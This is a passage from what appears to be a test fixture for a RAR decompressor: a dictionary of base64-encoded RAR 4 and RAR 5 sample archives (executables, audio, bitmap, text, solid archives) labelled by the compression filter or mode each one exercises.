        "8CNrSOfyOuCOizOrjuGdmEJnfkR9iR+VI/wmeoTPLj4me7CEkJkkH0kOuZ+bM/AGfW4DGgpkJoMiaD1GhtTQypoY"
        "IkVuDZI2aEkZc0UQaL2mi6xo6w0a3DA0cOhNJ7zSds0loaWiNLImlW4immfEJpvYabvGn6pp7I09USS3FokpNCSU"
        "aSbQk8YScMaiBNQtxvNQ9oTU3o1P5LeY+15Iyj2hJS/EpAkrDErjCVXNSlo1CS0mS04aqqNVZGq6pLrm5pf2ISXf"
        "DV441ciauiNZaGsXF61nvQkxDkxoiYrCZ6xM+0mVxp01LoSasya/cm4Im5Um7U1q58i1uRQmtpjXfqa6ANdNmv65"
        "r1z7tr5lCbDsGwwRsKE2PhNjlTYrnEqc+SEnJgnP2J2LJ24J1/Nkucntl8EJsp0nv4J6WJ7yGz05s1znls5JCT/l"
        "J/Vk/6ygoCg+ZQLjo20g0JtLo2mYKHxlDPFC9G1XHmtrGITa+gotyUUUUXgKOkKNcfuo++hKSoKTHlJ5ylsClzxS"
        "rcEKm7SEpqcpmxT/Ep+yU9WbZbhLbZ+Qm28xUdEqKUqI828Kbdbh1bfuISptyp25UyhuG5uIQ3C3E+qvShKrulV+"
        "hV2xV15V1JWLcZKsmkJWakrdGVsgVscbnOH2qSO5jkJupA3S5mN1qUJu5o3c+btb6Ot5XoTeWxvFwc3vdQm99Jvf"
        "ob5b6jt83Qm+lCuXFQrrdCV3cN/7jfrfXFv49CcClOAuMk4HmQnBfjg504K32bV/ZQlf8SvXG8cKnQnC7RwvqcNb"
        "7iuHYITh+c4i59M4lQhOJ3zi4c4q33vcXwISwiiwXOEFh6EJxow41ycZbkMrGeQlj4yxXOOnHukJx4M49cWS3JDW"
        "VAhLL1nIXOZHI8qE5EkcnxHJW5Nrk+RCWcsWa445ZzqE5XwOVWnKW5S60uEJaRZaLjuHLmEJy/kcuxOYtywXM8KE"
        "5lCWq4+Ja9hCWsyWz6Wy3LrW02hLeALdbgMW9MhLjIlx6i4W5iq5lUJcwRcrcGzm2aE5suc2IOctzP3O6yE51Yc9"
        "bhgc+HQnP950O2dBbm0uhRIToyJ0VuIp0XxCdL2HS7x0lucm6dkhOnVHTW4tF1JoS6jS6aHUW53rqQyE6kCfmtxv"
        "Pz/L8f+gAAAAAAACPrZ+P/QAAAAAAAAABH/v/j/0AAR+qP4/9ABH5z//A/2kr8Zv9fA/3f/uzgAdd1ZRAwUEAA==",
    "rar 4, calls":
        "UmFyIRoHAM+QcwAADQAAAAAAAAC4inQgkCsAYQQAALoRAAADs62X7ZOJml0dNQkApIEAAGNhbGxzLmV4ZQDACCFR"
        "ERDLzcGi+ZsjsZshiGochsJvM7pN5m9HOZvQ3mb0MQYChIEQYCwVFREREREREVHo9Izl6RnW8xnLFZ2BPhPhAn4H"
        "E/E4kmigoKCgoKCoqIiSk4fwhH8YSRUr1YE44JDuu7xb5+M+2hoWXmX73q9VXV5f+Zy6rLKqsrPe/i6w73q/tlen"
        "v8F/lMZgAQjdJrLjYCUA4NMBAAAAGidCArJdihlzJBckvgUjIqpgYlXKIgarJWwAgq2oDNVgRokghsBKR9LgGq1q"
        "ulv0XQ/6vUH7U2HS4TrNli68vL/pPdHBi8hUGRlYs7nqI1PWWtv8jHjJCa55rmqRVsIKFeM0cn87zlneuycMzGRb"
        "Ba2iFzc40ZUaouRdLH9+nTm1nrEVWLjcZgtPyM3hM81i7XtFbQ+K708msOKjkXWT3d5w3EesRUBRaNgtbY4kNluD"
        "VNzPlRbUYVhtE1gqa5FwJ77ObkSfnZjvcsy9v0mC3DMp/Nz7RpTkxNcqi19s9DyhKF4/vfZtGp5rtUuyupG5wc96"
        "VpxQp7jVB0qSy/FemKFyLqye+6sbYcuRU4vdnNqRq5dpluqakTYgfhXvsvVmDIT0vA2b8+oFBF2fMydnFJbc4ArX"
        "ZqRAD5j+ZlxqNBXPS5Gifr5iUEXv5o9azDkot3pkbtMfMp+7LEeNJkZ6XhYj++FqCLU6Y9lR6o3bZpQTlwPmbfmb"
        "0Tz+J+li7f/tZjkVQL4b5NaJKj3e8vJk3VdmKlWZX988Mz3FdBPeI01G8qoS1fWtqRsPJU+rfqHXMVIYEXU9g84J"
        "kJ6X58R81GGXx8RguXvhtfOHc5TcxqML1My9SbWdpzMf3xrV9/A7Eu29dguXbtbvi49F1zJNlR71X8vcN3oVJEel"
        "yvQFKZfL60jE+FSdcxchR4M0+jID0vIqiii7fhoRC54YEKFH1dVIADxfx04pPL59CCIYmCBXQo/YvT6MgPS8r9xS"
        "kXc3qEQusECNCnsg1ndC9DyjKFp7mZj//hu1i+rSoxPj8F1zA+jUkYWFwT6MWel5ulFIC7zMIRDsdBlfOgdltj6M"
        "hMK2IpZl9v6mh8Ie554EJx3PqjoyuYvLQUql3+XBENRcALMh2nAPoyMxM4ApOL76iQB96YBEhR7qzEpAWx2qUol4"
        "OwkIh2nKNDIEKO12B9k/ybtRSoX4Z8EQ+DLAKMh7vSH0ZCYvsMUml4eGCIarSSSAtssfUxZidnxSgX44AIh8V4gi"
        "Qo97yT6MiMbS8FIS8XABEO16wBb/04Vv0ydpGEyDrxSYXJ34Ih8m/AhMh4dvJABMwLAUsS8eyEhus9MCuZDuPOPs"
        "BgZP/QUpl+2uf6iA/MsCNDXNcKinf9fThbZQoovJl3MEO43wEaGNFc74+1TEmWMIpPLls7x4nyQ+jPD/geJfn2cY"
        "Gbe7FKReZ+RqE591d5T1EAur8+0TCZQzwpWLnc7JNTBP69GgWZD4+8PtQwM3G8FIC1zRYn3rE/0wKh/39oDEPXsA"
        "QAcA",
    "rar 4, sound":
        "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"
        "BkMCGTlP5PzIc/tXf7XEPXsAQAcA",
    "rar 4, picture":
        "UmFyIRoHAM+QcwAADQAAAAAAAADheXQgkC0AswEAAAAPAAADx7pwFZOJml0dNQsApIEAAHBpY3R1cmUuYm1wAMAA"
        "v4hf2un/u2lwAIPAAcG+oDK4oDNIMrk0ybdJYoFek3AJgAK01QDkxVk4kXDMRkHwzISAzM4jMxmIZmYzIAzRBmYZ"
        "miHTAWZmiAGaKMzDM0UZiTAWZmigGaMMzDM0YZkTAWZmjAmaIM0UpAxM0QZoxQCh5kGJmijNGKAIPJH5EKvAT5kk"
        "0DB2E7hb048Vms0Wgc47dkknDcBFRYglYhMQSSBinpwy4AQAjP9GHO/oXHtS5l5eXl4AAAAAAAAAAAAAAAAAAAAA"
        "AAAAAAAAAAAAAAAAAAAAHhEUwRVNPRQMlhfcb+NKrCvUuYloQdU4nD6wHYhuOw199/W9wDgBwA4AcAOAHADgB/pF"
        "FIopFFIopFFIopFFIp9PPZ57PPZ57PPZ57PPZ5758tt8tt8tt8tt8tt8tt8tt8tvx39b16YopFFIopFFIp9PPZ57"
        "PPZ57PPZ57PPZ5716fwevTFFIopFFIopFP659u973ve977gHADgBwA4AcAPYA4Af+ACM/0Z/QuOce1LmXl5eXgAA"
        "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAeAL+IZ/ap/9TEPXsAQAcA",
    "rar 4, itanium":
        "UmFyIRoHAM+QcwAADQAAAAAAAABwNXQgkC0AAAEAAMASAAADcUCyR5OJml0dNQsApIEAAGl0YW5pdW0uZXhlAMAN"
        "VMzM/hDdsuAzI3gjyR5o8huDyFfL7V3iwsFi5kkAofQWPewPwoi+BPAidbz7pnYACEsBeEaeCAgMDAAADg4ICAAA"
        "CAgAAGwRWgSsDMTMXAgYRiQI+aBEJRISRYWZDBQAJiVYmZADOBoI3AIwDE7RHYmh4tBVETNgjFojBt4GGAB///xN"
        "zBkXswbERLIyWkTEpgH0JIiDOMzEEQmHpuBGArIkA+KgMlSDUsWxcOab58tpdY8vBfUno9xpwP0Wf3tmpwrpjiVa"
        "JhbXlq4DhOEmvXAUitfDSNKXO1z2+dy1kPMGHv+uy3rpFbiNOGkb57ypJJR9ee8qSSSUfxt94t0gxD17AEAHAA==",
    "rar 4, differences":
        "UmFyIRoHAM+QcwAADQAAAAAAAADrdXQgkCsADQEAAHAXAAADtUyOAJOJml0dNQkApIEAAHNvdW5kLndhdgDADBUR"
        "DM/clvAgLQtKFhKFhoYZpRMbJKDgv4ZggWCFhWFlYIGAhbQ0LCzVgoWWiYWGKEkBAOTN3nG0wu9LVUrfg+0PJe9u"
        "LCdvzXsS8lmJYL2asxLQ4TtBy6Ww6ABC7gBER0vAZpBgOwnSC8Jdm3T6kFbWUToF1zhbJFMTj93ABJj1w79Xn86M"
        "08dygK9EmT0h46n1i2wGGHMG7MilEaenkXCzI+8nIov3Fb6XqGepAALlR3LytFaFPrGIKK2sX6ajs/69/k/Yv2Je"
        "V/5uZ6kAAvInw93eEvlu9fGnPcnCvUlqh3lLlWL4cMMOYNfaUpjTdKVwszPiJpUX7mt/ZupnqQAC5fz44z3d0AAv"
        "s5rEPXsAQAcA",
    "rar 4, text":
        "UmFyIRoHADvQcwgADQAAAAAAAADvfXSAkCsAQAMAAEYhAAADPWuj/5OJml0dNQkApIEAAHdvcmRzLnR4dADA5wD/"
        "MAzhuzqMGfytg90C0Al9NhUdsygtRXrzCcaMeFphOWjy9djfNSLbj8sdTNw+RJmi9dOkr2+wc1nPBLEVXBoyoznY"
        "R/KcN+C1u677GNMUaPktLAqKEy8bUu7FWxgroYLHU8LbKmgEaQB5mw2aC9k5/zZW4/J6kiqZ9UHwkmcKjmOO2sby"
        "9YqngwZRNJdxRMJcmLejIJGN4G/5EQS/1tK1yaxmxnw2HF+fsf8H2fbcpRHsIL0HVpVNIHzGHT8tF4sTBa86tHZW"
        "F/DweAc/2+02bTQPaYt8tNDOvAPsJzZB0tXaZUqqRXGh+GHt3txKqYqlGmuP8PlzTAB7pM3/6jPQHVxpcWuWsLoQ"
        "R0iFlgbj/UDCLuwbu3vPc/0GltvPe1H6Q+V+hDimVDAhkCCuSTYbs3wnpSC5dpn/WaREReDDSfj69tTLEFwqlGlw"
        "77YhDToeRwDNLCY56ccxObfasLr8rPIkZsnj28T00et++a//N6Zu0peMfVD+RFo5nE7C8C8sbxpgcIgvr/urh7M4"
        "PBuizPrQEHphqe/48SH5ErFnXsawJwsrCV0ql7FxBv0/8g3SN7fE9euvjXbMDGrnw7vnCSZzNpK6Iw789a+MxWkz"
        "ZkG+c+LEOe9Xeg6CPJiz3BfX85OJdCiZm62UV8+V82mkWATY5Gc9QiVFFVhtEe5QEaZX316ijK9RCBVhH3o6kO6e"
        "C0gx16xuFFr0i1BwWmRhoLpJpLcbIqq499M6PYhi20K5pPlp2ArUl9bgM6o/xfAY6AlqKwqPM76atYqvwwR6LUoi"
        "xg5o+4Ik6+wgZwxNP0ju+kLdOIJT/LHDV7G2KfPkVgrYPtoFtpFB/kmPideVQ2A1VkyGr4MdLKZBXO18j3Lv6tEK"
        "+YRIKxloSU2gGk8SCQ6okgaNHO36MYRrcvC5UUGFg2oYP0wqLEPBx7wrYY6yISL8Pkf7tP7i1PuN20qMWifruDjZ"
        "pKYFfX3h50yacDn3dAHZEQnv8uIXdf/6zrlRu2UjoD1q84EA+/WW7sdUxeq1EKW0akyoj0aUEA9EYzDUnNrWbvO0"
        "iOnK6waJM27LcDabToLqOw/u2sIEk87sl3jWSAAAv4hn9qn/1CEIdJCQKwAYAAAAKCMAAAPQdA2nk4maXR01CQCk"
        "gQAAemVyb3MuYmluAMCnAAD9Fiox2wwgyU8Ogf4AAL+IZ/ap/9TEPXsAQAcA",
    "rar 4, solid":
        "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",
    "rar 5, solid":
        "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",
    "rar 5, differences":
        "UmFyIRoHAQDz4YLrCwEFBwAGAQGAgIAAppps20YCAy7YAQDwLqSDAoAFAQlzb3VuZC53YXYiAgB+ro8iJ7wG+Eei"
        "QSXaoZJvqJwGHGiG+Ug/fMWZKGpHiQoDE4f1L2tw4DAUxEvVMERUI/glvIqKJJBoypE1NcSWCxhUck+GEVIitGiR"
        "vIE1FbampEjgRUjaoSJsrLUVBYe46F8EslD4zl+nSb6bvZNZ3fPbsmSbsmJzNm7JvzHwAFwFwMy0b/iDb23bJ4lo"
        "3svagy/J/1A6LXF4AANdLwXOwgtzmElsi0WUxxAwoXe3QlqoJmHKyVkPUcAJZj+LX7KS+f6v+N7uDQ5Xi96Vmgqk"
